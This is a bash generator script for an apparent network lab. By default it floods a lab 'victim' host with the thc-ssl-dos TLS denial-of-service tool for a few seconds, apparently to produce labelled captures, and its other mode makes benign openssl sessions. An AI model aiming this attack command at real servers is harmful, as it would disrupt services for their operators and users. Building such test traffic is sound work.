#!/bin/bash
# Generator entrypoint. MODE=attack runs the real thc-ssl-dos binary against the
# lab victim for a bounded time with a bounded parallel-connection count;
# MODE=benign produces ordinary TLS 1.2 sessions with openssl s_client.
set -u
MODE="${MODE:-attack}"
VICTIM_HOST="${VICTIM_HOST:-victim}"
VICTIM_PORT="${VICTIM_PORT:-443}"
PEERS="${PEERS:-8}"
ATTACK_SECONDS="${ATTACK_SECONDS:-12}"
BENIGN_SESSIONS="${BENIGN_SESSIONS:-4}"

# Give tcpdump and the victim a moment, then resolve the victim (the tool takes
# only a numeric IPv4 address, so resolve the service name here) and wait until
# its listener accepts TCP connections.
sleep 2
VICTIM_IP="$(getent hosts "$VICTIM_HOST" | awk '{print $1; exit}')"
if [ -z "$VICTIM_IP" ]; then
    echo "generator: cannot resolve $VICTIM_HOST" >&2
    exit 1
fi
ready=""
for _ in $(seq 1 50); do
    if (exec 3<>"/dev/tcp/$VICTIM_IP/$VICTIM_PORT") 2>/dev/null; then
        ready=1
        break
    fi
    sleep 0.2
done
if [ -z "$ready" ]; then
    echo "generator: victim $VICTIM_IP:$VICTIM_PORT never accepted TCP" >&2
    exit 1
fi

case "$MODE" in
    attack)
        rc=0
        timeout "${ATTACK_SECONDS}" stdbuf -oL thc-ssl-dos --accept --skip-delay -l "$PEERS" "$VICTIM_IP" "$VICTIM_PORT" || rc=$?
        # timeout(1) ends the uninterruptible attack loop with SIGTERM (124); anything else is a failure.
        if [ "$rc" -ne 0 ] && [ "$rc" -ne 124 ]; then
            echo "generator: thc-ssl-dos failed with exit $rc" >&2
            exit "$rc"
        fi
        ;;
    benign)
        for i in $(seq 1 "$BENIGN_SESSIONS"); do
            printf 'GET / HTTP/1.0\r\nHost: victim.invalid\r\n\r\n' \
                | timeout 15 openssl s_client -connect "$VICTIM_IP:$VICTIM_PORT" -tls1_2 -servername victim.invalid \
                || { echo "generator: benign session $i failed" >&2; exit 1; }
            sleep 1
        done
        ;;
    *)
        echo "generator: unknown MODE '$MODE'" >&2
        exit 2
        ;;
esac
exit 0
